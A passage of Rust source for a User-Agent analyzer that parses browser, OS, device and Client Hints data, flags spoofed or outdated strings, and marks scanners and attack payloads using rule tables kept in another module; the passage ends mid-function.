//! User-Agent parsing with hand-written rules.
//!
//! [`parse`] reads one User-Agent string. [`analyze`] reads pasted text: one
//! User-Agent, many of them, HTTP request headers (including Client Hints)
//! or web server log lines, and returns each distinct User-Agent with a
//! count. User-Agents are set by the client, so every result is a claim.

use std::collections::HashMap;

use serde::Serialize;

use super::rules::{ANDROID_VENDORS, BROWSERS, KNOWN, PAYLOADS, cat};

/// Largest input accepted, in bytes.
pub const MAX_INPUT: usize = 5 * 1024 * 1024;
/// Longest User-Agent parsed; longer ones are cut.
pub const MAX_UA: usize = 4096;
/// Most distinct User-Agents kept.
pub const MAX_DISTINCT: usize = 20_000;

/// What one User-Agent says about the client.
#[derive(Debug, Clone, Default, Serialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct UaInfo {
    pub browser: String,
    pub browser_version: String,
    pub engine: String,
    pub engine_version: String,
    pub os: String,
    pub os_version: String,
    pub arch: String,
    /// desktop, mobile, tablet, tv, console, wearable, bot or unknown.
    pub device: String,
    pub vendor: String,
    pub model: String,
    /// Category key, see `rules::cat`.
    pub category: String,
    /// Bot, tool or library name, when one was recognized.
    pub agent: String,
    pub agent_version: String,
    /// Security scanner or attack payload.
    pub flagged: bool,
    pub notes: Vec<String>,
}

/// Client Hints headers pasted with the User-Agent.
#[derive(Debug, Clone, Default, Serialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Hints {
    /// Brands without the GREASE entry: (name, version).
    pub brands: Vec<(String, String)>,
    pub platform: String,
    pub platform_version: String,
    pub mobile: Option<bool>,
    pub model: String,
    pub arch: String,
    pub bitness: String,
}

impl Hints {
    fn is_empty(&self) -> bool {
        *self == Hints::default()
    }
}

/// One distinct User-Agent from the input.
#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Entry {
    pub ua: String,
    pub count: u64,
    /// First line it was seen on, from 1.
    pub line: usize,
    /// The User-Agent was longer than [`MAX_UA`] and was cut.
    pub cut: bool,
    pub info: UaInfo,
}

/// Result of [`analyze`].
#[derive(Debug, Clone, Default, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct Analysis {
    /// Distinct User-Agents, most frequent first.
    pub entries: Vec<Entry>,
    /// Client Hints found in the input, if any.
    pub hints: Option<Hints>,
    /// User-Agents read, counting repeats.
    pub requests: u64,
    /// Non-empty lines that held no User-Agent (other headers, comments).
    pub skipped: usize,
    /// How the input was read, such as "web server log".
    pub source: String,
    /// Stopped at [`MAX_DISTINCT`] distinct User-Agents.
    pub truncated: bool,
    pub notes: Vec<String>,
    pub error: Option<String>,
}

// ---------------------------------------------------------------------------
// Small string helpers.

/// Position of `needle` in `hay` at a token start: the character before it,
/// if any, is not a letter or digit.
fn find_token(hay: &str, needle: &str) -> Option<usize> {
    let mut from = 0;
    while let Some(p) = hay[from..].find(needle) {
        let at = from + p;
        let ok = at == 0
            || !hay[..at]
                .chars()
                .next_back()
                .is_some_and(|c| c.is_ascii_alphanumeric());
        if ok {
            return Some(at);
        }
        from = at + needle.len();
    }
    None
}

/// The version that starts at `s`: digits, dots and underscores (as dots).
fn version_at(s: &str) -> String {
    let v: String = s
        .chars()
        .take_while(|c| c.is_ascii_digit() || *c == '.' || *c == '_')
        .take(32)
        .map(|c| if c == '_' { '.' } else { c })
        .collect();
    v.trim_end_matches('.').to_string()
}

/// The version after `token` (which ends in `/` or a space), if present.
fn version_after(ua: &str, token: &str) -> Option<String> {
    let at = find_token(ua, token)?;
    Some(version_at(&ua[at + token.len()..]))
}

fn major(v: &str) -> u32 {
    v.split('.')
        .next()
        .and_then(|m| m.parse().ok())
        .unwrap_or(0)
}

/// The text between `start` (exclusive) and the next `;` or `)`.
fn field_after<'a>(ua: &'a str, start: &str) -> Option<&'a str> {
    let at = ua.find(start)? + start.len();
    let rest = &ua[at..];
    let end = rest.find([';', ')']).unwrap_or(rest.len());
    Some(rest[..end].trim())
}

// ---------------------------------------------------------------------------
// Parsing one User-Agent.

/// Parse one User-Agent string.
pub fn parse(ua: &str) -> UaInfo {
    let mut i = UaInfo::default();
    let ua = ua.trim();
    if ua.is_empty() || ua == "-" {
        i.category = cat::UNKNOWN.into();
        i.device = "unknown".into();
        i.notes.push("Empty User-Agent: browsers always send one, so this is a script, a tool or a stripped header.".into());
        return i;
    }
    let lower = ua.to_ascii_lowercase();

    detect_payload(&lower, &mut i);
    if i.category.is_empty() {
        detect_known(ua, &lower, &mut i);
    }
    detect_os(ua, &mut i);
    detect_browser(ua, &mut i);
    detect_engine(ua, &mut i);
    if i.category.is_empty() {
        detect_generic_bot(ua, &lower, &mut i);
    }
    if i.category.is_empty() {
        // A TV or console built-in browser has an engine but no browser token.
        let browserish =
            !i.browser.is_empty() || !i.engine.is_empty() && ua.starts_with("Mozilla/");
        i.category = if browserish {
            cat::BROWSER.into()
        } else {
            cat::UNKNOWN.into()
        };
    }
    set_device(ua, &mut i);
    oddities(ua, &lower, &mut i);
    i
}

fn detect_payload(lower: &str, i: &mut UaInfo) {
    let mut seen = Vec::new();
    for (needle, what) in PAYLOADS {
        if lower.contains(needle) && !seen.contains(what) {
            seen.push(*what);
        }
    }
    if !seen.is_empty() {
        i.category = cat::ATTACK.into();
        i.flagged = true;
        i.agent = "Attack payload".into();
        i.notes.push(format!(
            "Contains an attack payload ({}). This is an exploit attempt aimed at software that logs or processes the User-Agent; check whether the target is vulnerable and block the source.",
            seen.join(", ")
        ));
    }
}

fn detect_known(ua: &str, lower: &str, i: &mut UaInfo) {
    for k in KNOWN {
        let Some(at) = find_token(lower, k.needle) else {
            continue;
        };
        i.category = k.cat.into();
        i.agent = k.name.into();
        let after = &ua[at + k.needle.len()..];
        let after = after.strip_prefix(['/', ' ']).unwrap_or(after);
        i.agent_version = version_at(after);
        if !k.note.is_empty() {
            i.notes.push(k.note.into());
        }
        match k.cat {
            cat::SCANNER => {
                i.flagged = true;
                if k.note.is_empty() {
                    i.notes.push("Security scanner or attack tool. Expected only during an authorized test; otherwise treat the source as hostile.".into());
                }
            }
            cat::SEARCH => i.notes.push(verify_note(k.name)),
            cat::AI => i.notes.push("AI crawler or AI assistant fetching pages. Most honor robots.txt by name; the User-Agent alone does not prove who sent it.".into()),
            _ => {}
        }
        return;
    }
}

/// How to check that a search crawler is real.
fn verify_note(name: &str) -> String {
    let how = if name.contains("Google")
        || name.contains("Mediapartners")
        || name.contains("AdsBot")
        || name.contains("Storebot")
    {
        "reverse DNS of the source should end in googlebot.com, google.com or googleusercontent.com, and resolve back to the same address"
    } else if name.contains("Bing") || name.contains("msnbot") || name.contains("AdIdx") {
        "reverse DNS of the source should end in search.msn.com and resolve back to the same address"
    } else if name.contains("Applebot") {
        "reverse DNS of the source should end in applebot.apple.com"
    } else if name.contains("Yandex") {
        "reverse DNS of the source should end in yandex.ru, yandex.net or yandex.com"
    } else if name.contains("Baidu") {
        "reverse DNS of the source should end in baidu.com or baidu.jp"
    } else if name.contains("DuckDuck") {
        "the source should be in DuckDuckGo's published address list"
    } else {
        "check the source address against the operator's published ranges or reverse DNS"
    };
    format!("Anyone can claim to be {name}. To verify: {how}.")
}

fn detect_generic_bot(ua: &str, lower: &str, i: &mut UaInfo) {
    let words = ["bot", "crawler", "spider", "scraper", "crawl"];
    let has_word = words.iter().any(|w| {
        let mut from = 0;
        while let Some(p) = lower[from..].find(w) {
            let at = from + p;
            // "CUBOT" is a phone brand, not a bot.
            if !(w == &"bot" && lower[..at].ends_with("cu")) {
                return true;
            }
            from = at + w.len();
        }
        false
    });
    if has_word || lower.contains("+http") {
        i.category = cat::BOT.into();
        // Name: the token holding the bot word, or the first product token.
        let name = ua
            .split([' ', ';', '(', ')', ','])
            .find(|t| {
                let tl = t.to_ascii_lowercase();
                words.iter().any(|w| tl.contains(w))
                    && !tl.starts_with("http")
                    && !tl.starts_with("+http")
            })
            .unwrap_or("");
        let (n, v) = name.split_once('/').unwrap_or((name, ""));
        i.agent = n
            .trim_matches(|c: char| !c.is_ascii_alphanumeric() && c != '-' && c != '_')
            .to_string();
        i.agent_version = version_at(v);
        i.notes
            .push("Calls itself a bot or crawler but is not in the built-in list.".into());
    }
}

fn detect_os(ua: &str, i: &mut UaInfo) {
    let set = |i: &mut UaInfo, os: &str, v: String| {
        i.os = os.into();
        i.os_version = v;
    };
    if let Some(v) = version_after(ua, "Windows Phone ") {
        set(i, "Windows Phone", v);
    } else if ua.contains("Xbox") {
        let model = if ua.contains("Xbox Series") {
            "Xbox Series X|S"
        } else if ua.contains("Xbox One") {
            "Xbox One"
        } else {
            "Xbox"
        };
        set(i, "Xbox OS", String::new());
        i.vendor = "Microsoft".into();
        i.model = model.into();
    } else if let Some(at) = ua.find("PlayStation ") {
        set(
            i,
            "PlayStation",
            version_after(ua, "PlayStation 5 ")
                .or_else(|| version_after(ua, "PlayStation 4 "))
                .unwrap_or_default(),
        );
        i.vendor = "Sony".into();
        i.model = ua[at..]
            .split([';', ')'])
            .next()
            .unwrap_or("PlayStation")
            .split(' ')
            .take(2)
            .collect::<Vec<_>>()
            .join(" ");
    } else if ua.contains("Nintendo Switch") {
        set(i, "Nintendo Switch", String::new());
        i.vendor = "Nintendo".into();
        i.model = "Switch".into();
    } else if let Some(nt) = version_after(ua, "Windows NT ") {
        let (name, v) = match nt.as_str() {
            "10.0" => ("Windows", "10 or 11"),
            "6.3" => ("Windows", "8.1"),
            "6.2" => ("Windows", "8"),
            "6.1" => ("Windows", "7"),
            "6.0" => ("Windows", "Vista"),
            "5.2" => ("Windows", "XP x64 or Server 2003"),
            "5.1" => ("Windows", "XP"),
            "5.0" => ("Windows", "2000"),
            _ => ("Windows", ""),
        };
        set(
            i,
            name,
            if v.is_empty() {
                format!("NT {nt}")
            } else {
                v.into()
            },
        );
        if nt == "10.0" {
            i.notes.push("Windows 10 and 11 both send Windows NT 10.0. Sec-CH-UA-Platform-Version tells them apart (13 or higher is Windows 11).".into());
        } else if !v.is_empty() && nt != "10.0" {
            i.notes.push(format!("Windows {v} is out of support."));
        }
    } else if ua.contains("Windows 98") || ua.contains("Win98") {
        set(i, "Windows", "98".into());
    } else if ua.contains("Windows 95") || ua.contains("Win95") {
        set(i, "Windows", "95".into());
    } else if ua.contains("iPhone") || ua.contains("iPad") || ua.contains("iPod") {
        let v = version_after(ua, "iPhone OS ")
            .or_else(|| version_after(ua, "CPU OS "))
            .unwrap_or_default();
        let ipad = ua.contains("iPad");
        let os = if ipad && major(&v) >= 13 {
            "iPadOS"
        } else {
            "iOS"
        };
        set(i, os, v);
        i.vendor = "Apple".into();
        i.model = if ipad {
            "iPad"
        } else if ua.contains("iPod") {
            "iPod touch"
        } else {
            "iPhone"
        }
        .into();
    } else if ua.contains("Apple TV") || ua.contains("AppleTV") || ua.contains("tvOS") {
        set(i, "tvOS", version_after(ua, "tvOS ").unwrap_or_default());
        i.vendor = "Apple".into();
        i.model = "Apple TV".into();
    } else if ua.contains("Watch OS") || ua.contains("watchOS") {
        set(
            i,
            "watchOS",
            version_after(ua, "watchOS ")
                .or_else(|| version_after(ua, "Watch OS "))
                .unwrap_or_default(),
        );
        i.vendor = "Apple".into();
        i.model = "Apple Watch".into();
    } else if let Some(v) =
        version_after(ua, "Mac OS X ").or_else(|| version_after(ua, "Mac OS X/"))
    {
        set(i, "macOS", v.clone());
        if let Some(name) = macos_name(&v) {
            i.os_version = format!("{v} ({name})");
        }
        i.vendor = "Apple".into();
        i.model = "Mac".into();
        if v == "10.15.7" || v == "10.15" {
            i.notes.push("Browsers report macOS 10.15.7 (Firefox: 10.15) on every macOS since 11 Big Sur, so the real version may be newer. Sec-CH-UA-Platform-Version has the real one.".into());
        }
        if ua.contains("Intel Mac OS X")
            && ua.contains("Safari/")
            && !ua.contains("Chrome/")
            && !ua.contains("Firefox/")
        {
            i.notes.push("iPads send this same desktop Safari User-Agent by default, and Apple silicon Macs still say Intel.".into());
        } else if ua.contains("Intel Mac OS X") {
            i.notes
                .push("Apple silicon Macs still say Intel in the User-Agent.".into());
        }
    } else if ua.contains("Macintosh") || ua.contains("Mac_PowerPC") {
        set(i, "macOS", String::new());
        i.vendor = "Apple".into();
        i.model = "Mac".into();
    } else if ua.contains("CrOS ") {
        let v = field_after(ua, "CrOS ")
            .map(|f| f.split(' ').nth(1).unwrap_or("").to_string())
            .unwrap_or_default();
        set(i, "ChromeOS", v);
    } else if ua.contains("KAIOS") || ua.contains("KaiOS") {
        set(
            i,
            "KaiOS",
            version_after(ua, "KAIOS/")
                .or_else(|| version_after(ua, "KaiOS/"))
                .unwrap_or_default(),
        );
    } else if ua.contains("HarmonyOS") || ua.contains("OpenHarmony") {
        set(
            i,
            "HarmonyOS",
            version_after(ua, "HarmonyOS ")
                .or_else(|| version_after(ua, "OpenHarmony "))
                .unwrap_or_default(),
        );
    } else if ua.contains("Android") {
        let v = version_after(ua, "Android ").unwrap_or_default();
        set(i, "Android", v.clone());
        android_model(ua, i);
        if v == "10" && i.model == "K" {
            i.notes.push("Chrome reduced User-Agent: Android version is always 10 and the model K. Sec-CH-UA-Platform-Version and Sec-CH-UA-Model have the real values.".into());
            i.model.clear();
        }
    } else if ua.contains("Tizen") {
        set(i, "Tizen", version_after(ua, "Tizen ").unwrap_or_default());
        i.vendor = "Samsung".into();
    } else if ua.contains("Web0S") || ua.contains("webOS") || ua.contains("WebOS") {
        set(i, "webOS", String::new());
        i.vendor = "LG".into();
    } else if ua.contains("Roku") {
        set(i, "Roku OS", String::new());
        i.vendor = "Roku".into();
    } else if ua.contains("CrKey") {
        set(
            i,
            "Chromecast",
            version_after(ua, "CrKey/").unwrap_or_default(),
        );
        i.vendor = "Google".into();
        i.model = "Chromecast".into();
    } else if ua.contains("BB10") || ua.contains("BlackBerry") {
        set(
            i,
            "BlackBerry",
            version_after(ua, "Version/").unwrap_or_default(),
        );
        i.vendor = "BlackBerry".into();
    } else if ua.contains("SymbianOS") || ua.contains("Symbian/") {
        set(i, "Symbian", String::new());
    } else if ua.contains("FreeBSD") {
        set(i, "FreeBSD", String::new());
    } else if ua.contains("OpenBSD") {
        set(i, "OpenBSD", String::new());
    } else if ua.contains("NetBSD") {
        set(i, "NetBSD", String::new());
    } else if ua.contains("SunOS") {
        set(i, "Solaris", String::new());
    } else if ua.contains("Linux") || ua.contains("X11") {
        let distros = [
            ("Ubuntu", "Ubuntu"),
            ("Fedora", "Fedora"),
            ("Debian", "Debian"),
            ("Linux Mint", "Linux Mint"),
            ("Mint", "Linux Mint"),
            ("CentOS", "CentOS"),
            ("Red Hat", "Red Hat"),
            ("openSUSE", "openSUSE"),
            ("SUSE", "SUSE"),
            ("Manjaro", "Manjaro"),
            ("Arch Linux", "Arch Linux"),
            ("Gentoo", "Gentoo"),
        ];
        let d = distros
            .iter()
            .find(|(t, _)| ua.contains(t))
            .map(|(_, n)| *n);
        set(
            i,
            d.unwrap_or("Linux"),
            d.and_then(|n| version_after(ua, &format!("{n}/")))
                .unwrap_or_default(),
        );
    } else if let Some(v) = version_after(ua, "Darwin/") {
        // Apps using CFNetwork send the Darwin kernel version.
        set(i, "Apple OS (Darwin)", v);
        i.vendor = "Apple".into();
    }

    // Architecture.
    let arch = if ua.contains("WOW64") {
        i.notes
            .push("WOW64: a 32-bit browser on 64-bit Windows.".into());
        "x64"
    } else if ua.contains("Win64")
        || ua.contains("x86_64")
        || ua.contains("x64")
        || ua.contains("amd64")
    {
        "x64"
    } else if ua.contains("aarch64") || ua.contains("arm64") || ua.contains("ARM64") {
        "ARM64"
    } else if ua.contains("armv7") || ua.contains("armv8l") || ua.contains("ARM;") {
        "ARM"
    } else if ua.contains("i686") || ua.contains("i386") || ua.contains("x86;") {
        "x86"
    } else {
        ""
    };
    i.arch = arch.into();

    // TV vendors.
    if i.vendor.is_empty() {
        for (t, v) in [
            ("BRAVIA", "Sony"),
            ("SmartTV", ""),
            ("SMART-TV", ""),
            ("HbbTV", ""),
            ("Hisense", "Hisense"),
            ("VIDAA", "Hisense"),
            ("Philips", "Philips"),
            ("Vizio", "Vizio"),
        ] {
            if ua.contains(t) && !v.is_empty() {
                i.vendor = v.into();
                break;
            }
        }
    }
}

fn macos_name(v: &str) -> Option<&'static str> {
    let mut parts = v.split('.');
    let a: u32 = parts.next()?.parse().ok()?;
    let b: u32 = parts.next().and_then(|x| x.parse().ok()).unwrap_or(0);
    Some(match (a, b) {
        (10, 4) => "Tiger",
        (10, 5) => "Leopard",
        (10, 6) => "Snow Leopard",
        (10, 7) => "Lion",
        (10, 8) => "Mountain Lion",
        (10, 9) => "Mavericks",
        (10, 10) => "Yosemite",
        (10, 11) => "El Capitan",
        (10, 12) => "Sierra",
        (10, 13) => "High Sierra",
        (10, 14) => "Mojave",
        (10, 15) => "Catalina",
        (11, _) => "Big Sur",
        (12, _) => "Monterey",
        (13, _) => "Ventura",
        (14, _) => "Sonoma",
        (15, _) => "Sequoia",
        (26, _) => "Tahoe",
        _ => return None,
    })
}

fn android_model(ua: &str, i: &mut UaInfo) {
    // "(Linux; Android 14; SM-S918B Build/UP1A...)" or "(Linux; Android 10; K)".
    let Some(open) = ua.find("Android") else {
        return;
    };
    let rest = &ua[open..];
    let end = rest.find(')').unwrap_or(rest.len());
    let model = rest[..end]
        .split(';')
        .skip(1)
        .map(|f| f.split(" Build").next().unwrap_or(f).trim())
        .find(|f| {
            !f.is_empty()
                && !matches!(*f, "U" | "I" | "N" | "wv" | "Mobile" | "Tablet")
                && !is_locale(f)
        })
        .unwrap_or("");
    if model.is_empty() {
        return;
    }
    i.model = model.chars().take(64).collect();
    if let Some((_, v)) = ANDROID_VENDORS.iter().find(|(p, _)| model.starts_with(p)) {
        i.vendor = (*v).into();
    }
}

/// A locale such as en-us or zh-CN.
fn is_locale(s: &str) -> bool {
    let b = s.as_bytes();
    (b.len() == 5 && b[2] == b'-' || b.len() == 2)
        && s.chars().all(|c| c.is_ascii_alphabetic() || c == '-')
}

fn detect_browser(ua: &str, i: &mut UaInfo) {
    let in_app = |i: &mut UaInfo, cat_: &str| {
        if cat_ == cat::APP && (i.category.is_empty() || i.category == cat::BROWSER) {
            i.category = cat::APP.into();
            i.notes.push("In-app browser or app webview: it can behave differently from the full browser (cookies, downloads, SSO).".into());
        }
    };
    for (token, name, c) in BROWSERS {
        if let Some(at) = find_token(ua, token) {
            i.browser = (*name).into();
            i.browser_version = version_at(&ua[at + token.len()..]);
            if *token == "Line/"
                && !ua.contains("Mobile")
                && !ua.contains("Android")
                && !ua.contains("iPhone")
            {
                // "Line/" in a desktop UA is rare; keep it but do not call it in-app.
                break;
            }
            in_app(i, c);
            if ua.contains("; wv)") && *token == "Chrome/" {
                i.browser = "Android WebView".into();
                i.category = cat::APP.into();
                i.notes.push(
                    "Android WebView: a page shown inside an app, not the Chrome browser.".into(),
                );
            }
            return;
        }
    }
    if let Some(v) = version_after(ua, "MSIE ") {
        i.browser = "Internet Explorer".into();
        i.browser_version = v;
    } else if ua.contains("Trident/") && ua.contains("rv:") {
        i.browser = "Internet Explorer".into();
        i.browser_version = version_after(ua, "rv:").unwrap_or_default();
    } else if ua.starts_with("Opera/") || ua.contains("Opera ") {
        i.browser = "Opera (Presto)".into();
        i.browser_version = version_after(ua, "Version/")
            .or_else(|| version_after(ua, "Opera/"))
            .unwrap_or_default();
    } else if ua.contains("Safari/") && ua.contains("Version/") && ua.contains("Android") {
        i.browser = "Android Browser".into();
        i.browser_version = version_after(ua, "Version/").unwrap_or_default();
    } else if ua.contains("Safari/") && ua.contains("Version/") {
        i.browser = if ua.contains("Mobile/") {
            "Mobile Safari"
        } else {
            "Safari"
        }
        .into();
        i.browser_version = version_after(ua, "Version/").unwrap_or_default();
    } else if ua.contains("AppleWebKit/")
        && (ua.contains("iPhone") || ua.contains("iPad") || ua.contains("iPod"))
    {
        i.browser = "iOS WebView".into();
        if i.category.is_empty() {
            i.category = cat::APP.into();
            i.notes
                .push("iOS app webview (no Safari token): a page shown inside an app.".into());
        }
    } else if ua.contains("CFNetwork/") {
        i.browser = "iOS or macOS app (CFNetwork)".into();
        i.browser_version = version_after(ua, "CFNetwork/").unwrap_or_default();
        if i.category.is_empty() {
            i.category = cat::APP.into();
        }
    } else if ua.contains("Dalvik/") {
        i.browser = "Android app (Dalvik)".into();
        i.browser_version = version_after(ua, "Dalvik/").unwrap_or_default();
        if i.category.is_empty() {
            i.category = cat::APP.into();
        }
    }
}

fn detect_engine(ua: &str, i: &mut UaInfo) {
    let ios = ua.contains("iPhone") || ua.contains("iPad") || ua.contains("iPod");
    let (e, v) = if let Some(v) = version_after(ua, "Edge/") {
        ("EdgeHTML", v)
    } else if let Some(v) = version_after(ua, "Trident/") {
        ("Trident", v)
    } else if let Some(v) = version_after(ua, "Presto/") {
        ("Presto", v)
    } else if ios && ua.contains("AppleWebKit/") {
        if matches!(
            i.browser.as_str(),
            "Chrome" | "Firefox" | "Microsoft Edge" | "Opera"
        ) {
            i.notes.push(format!(
                "{} on iOS uses Apple's WebKit engine, not its desktop engine.",
                i.browser
            ));
        }
        (
            "WebKit",
            version_after(ua, "AppleWebKit/").unwrap_or_default(),
        )
    } else if let Some(v) = version_after(ua, "Chrome/")
        .or_else(|| version_after(ua, "Chromium/"))
        .or_else(|| version_after(ua, "HeadlessChrome/"))
    {
        ("Blink", v)
    } else if ua.contains("Gecko/") && ua.contains("rv:") {
        ("Gecko", version_after(ua, "rv:").unwrap_or_default())
    } else if let Some(v) = version_after(ua, "AppleWebKit/") {
        ("WebKit", v)
    } else if ua.contains("MSIE ") {
        ("Trident", String::new())
    } else {
        return;
    };
    i.engine = e.into();
    i.engine_version = v;
}

fn set_device(ua: &str, i: &mut UaInfo) {
    let botlike = matches!(
        i.category.as_str(),
        cat::SEARCH
            | cat::AI
            | cat::SEO
            | cat::PREVIEW
            | cat::MONITORING
            | cat::HEADLESS
            | cat::LIBRARY
            | cat::SYSTEM
            | cat::SCANNER
            | cat::ATTACK
            | cat::BOT
    );
    let tv = [
        "SmartTV",
        "SMART-TV",
        "Smart-TV",
        "HbbTV",
        "BRAVIA",
        "Tizen",
        "Web0S",
        "webOS.TV",
        "Roku",
        "CrKey",
        "AFT",
        "GoogleTV",
        "Android TV",
        "AppleTV",
        "Apple TV",
        "tvOS",
        "VIDAA",
    ];
    let d = if botlike {
        "bot"
    } else if ["Xbox OS", "PlayStation", "Nintendo Switch"].contains(&i.os.as_str()) {
        "console"
    } else if tv.iter().any(|t| ua.contains(t)) && !ua.contains("Mobile") {
        "tv"
    } else if i.os == "watchOS" || ua.contains("Wear OS") {
        "wearable"
    } else if i.model == "iPad"
        || ua.contains("Tablet")
        || i.model.starts_with("KF")
        || ua.contains("Silk/") && !ua.contains("Mobile")
    {
        "tablet"
    } else if i.model == "iPhone"
        || i.model == "iPod touch"
        || matches!(
            i.os.as_str(),
            "Windows Phone" | "KaiOS" | "BlackBerry" | "Symbian"
        )
    {
        "mobile"
    } else if i.os == "Android" || i.os == "HarmonyOS" {
        if ua.contains("Mobile") {
            "mobile"
        } else {
            "tablet"
        }
    } else if [
        "Windows",
        "macOS",
        "Linux",
        "ChromeOS",
        "Ubuntu",
        "Fedora",
        "Debian",
        "Linux Mint",
        "CentOS",
        "Red Hat",
        "openSUSE",
        "SUSE",
        "Manjaro",
        "Arch Linux",
        "Gentoo",
        "FreeBSD",
        "OpenBSD",
        "NetBSD",
        "Solaris",
    ]
    .contains(&i.os.as_str())
    {
        "desktop"
    } else {
        "unknown"
    };
    i.device = d.into();
}

fn oddities(ua: &str, lower: &str, i: &mut UaInfo) {
    let m = major(&i.browser_version);
    // Chrome reduced User-Agent: MINOR.BUILD.PATCH are zero since Chrome 101.
    let chromium = matches!(
        i.browser.as_str(),
        "Chrome" | "Microsoft Edge" | "Opera" | "Android WebView" | "Chromium" | "Headless Chrome"
    );
    if let Some(cv) = version_after(ua, "Chrome/")
        && cv.ends_with(".0.0.0")
        && major(&cv) >= 101
    {
        i.notes.push("Chrome reduced User-Agent: only the major version is real (x.0.0.0). Sec-CH-UA-Full-Version-List has the full version.".into());
    }
    // Old versions.
    let old = match i.browser.as_str() {
        "Chrome" | "Microsoft Edge" | "Chromium" if m > 0 && m < 109 => Some("before 2023"),
        "Firefox" if m > 0 && m < 109 && !ua.contains("FxiOS") => Some("before 2023"),
        "Safari" | "Mobile Safari" if m > 0 && m < 16 => Some("before late 2022"),
        "Internet Explorer" => Some("retired in June 2022"),
        _ => None,
    };
    if let Some(when) = old {
        i.notes.push(format!(
            "{} {} is from {when}. Old versions are common in scanners and scripts that copy a stale User-Agent, or on unpatched devices.",
            i.browser,
            i.browser_version
        ));
    }
    if chromium && m > 250 {
        i.notes.push(format!(
            "Version {m} is far beyond any released {}: the string is made up.",
            i.browser
        ));
    }
    // Impossible combinations.
    if i.os == "Windows" && matches!(i.browser.as_str(), "Safari" | "Mobile Safari") && m > 5 {
        i.notes.push(
            "Impossible: Safari for Windows stopped at 5.1.7 (2012). This User-Agent is spoofed."
                .into(),
        );
    }
    if (ua.contains("iPhone") || ua.contains("iPad")) && ua.contains("Windows NT") {
        i.notes
            .push("Impossible: claims both iOS and Windows. This User-Agent is spoofed.".into());
    }
    if ua.contains("Android") && ua.contains("Windows NT") && i.os != "Windows Phone" {
        i.notes.push(
            "Impossible: claims both Android and Windows. This User-Agent is spoofed.".into(),
        );
    }
    if ua.contains("Macintosh") && ua.contains("Windows NT") {
        i.notes
            .push("Impossible: claims both macOS and Windows. This User-Agent is spoofed.".into());
    }
    if i.browser == "Internet Explorer"
        && i.os == "Windows"
        && i.os_version == "10 or 11"
        && m > 0
        && m < 11
    {
        i.notes.push(format!(
            "Impossible: Internet Explorer {m} never ran on Windows 10 or 11."
        ));
    }
    if i.browser == "Firefox"
        && !ua.contains("Gecko/")
        && !ua.contains("FxiOS")
        && i.category == cat::BROWSER
    {
        i.notes
            .push("Firefox without the Gecko token: not a real Firefox User-Agent.".into());
    }
    if i.category == cat::BROWSER && !ua.starts_with("Mozilla/") && !ua.starts_with("Opera/") {
        i.notes
            .push("Real browsers start the User-Agent with Mozilla/5.0; this one does not.".into());
    }
    if lower == "mozilla/5.0" || lower == "mozilla/4.0" || lower == "mozilla" {
        i.category = cat::BOT.into();
        i.device = "bot".into();
        i.notes.push(
            "Bare Mozilla token with nothing else: a script or scanner, not a browser.".into(),
        );
    }
    // iOS 26 Safari keeps the OS version at 18.x.
    if matches!(i.os.as_str(), "iOS" | "iPadOS")
        && major(&i.os_version) == 18
        && ua.contains("Version/")
    {
        let sv = version_after(ua, "Version/").unwrap_or_default();
        if major(&sv) >= 26 {
            i.notes.push(format!("Safari {sv} keeps the OS version at 18.x; the device probably runs iOS {} or later.", major(&sv)));
        }
    }
    if ua.len() > 512 {
        i.notes.push(format!(
            "Unusually long ({} bytes): real browsers send about 100 to 250.",
            ua.len()
        ));
    }
    if ua.chars().any(|c| c.is_control()) {
        i.notes
            .push("Contains control characters, which no real client sends.".into());
    } else if !ua.is_ascii() {
        i.notes
            .push("Contains non-ASCII characters, which browsers do not send.".into());
    }
}

// ---------------------------------------------------------------------------
// Client Hints.

/// Parse a structured header list such as
/// `"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"`.
fn parse_brands(v: &str) -> Vec<(String, String)> {
    let mut out = Vec::new();
    for item in v.split(',').take(16) {
        let mut parts = item.split(';');
        let name = parts
            .next()
            .unwrap_or("")
            .trim()
            .trim_matches('"')
            .to_string();
        let ver = parts
            .find_map(|p| p.trim().strip_prefix("v="))
            .unwrap_or("")
            .trim_matches('"')
            .to_string();
        let grease = name.contains("Brand") && (name.contains("Not") || name.contains("not"));
        if !name.is_empty() && !grease {
            out.push((
                name.chars().take(64).collect(),
                ver.chars().take(32).collect(),
            ));
        }
    }
    out
}

fn unquote(v: &str) -> String {
    v.trim().trim_matches('"').chars().take(64).collect()
}

/// Add one Client Hints header to `h`. Returns false if `name` is not one.
fn add_hint(h: &mut Hints, name: &str, value: &str) -> bool {
    match name {
        "sec-ch-ua" => {
            if h.brands.is_empty() {
                h.brands = parse_brands(value);
            }
        }
        "sec-ch-ua-full-version-list" => h.brands = parse_brands(value),
        "sec-ch-ua-platform" => h.platform = unquote(value),
        "sec-ch-ua-platform-version" => h.platform_version = unquote(value),
        "sec-ch-ua-mobile" => h.mobile = Some(value.trim() == "?1"),
        "sec-ch-ua-model" => h.model = unquote(value),
        "sec-ch-ua-arch" => h.arch = unquote(value),
        "sec-ch-ua-bitness" => h.bitness = unquote(value),
        "sec-ch-ua-full-version" | "sec-ch-ua-wow64" | "sec-ch-ua-form-factors" => {}
        _ => return false,
    }
    true
}

/// Apply Client Hints to a parsed User-Agent.
pub fn apply_hints(i: &mut UaInfo, h: &Hints) {
    // The most specific brand: not Chromium when another is present.
    if let Some((name, ver)) = h
        .brands
        .iter()
        .find(|(n, _)| n != "Chromium")
        .or_else(|| h.brands.first())
    {
        let shown = match name.as_str() {
            "Google Chrome" => "Chrome",
            "Microsoft Edge" => "Microsoft Edge",
            n => n,
        };
        if i.browser.is_empty()
            || i.browser == shown
            || (i.browser == "Chrome" && shown != "Chrome")
        {
            if i.browser.is_empty() || i.browser == "Chrome" {
                i.browser = shown.to_string();
            }
            if ver.len() > i.browser_version.len() || i.browser_version.is_empty() {
                i.browser_version = ver.clone();
            }
        } else {
            i.notes.push(format!(
                "Client Hints name {shown} but the User-Agent says {}.",
                i.browser
            ));
        }
    }
    if !h.platform.is_empty() {
        let p = h.platform.as_str();
        let ua_os = i.os.as_str();
        let same = match p {
            "Windows" => ua_os == "Windows",
            "macOS" => ua_os == "macOS",
            "Android" => ua_os == "Android",
            "Chrome OS" | "ChromeOS" => ua_os == "ChromeOS",
            "iOS" => ua_os == "iOS" || ua_os == "iPadOS",
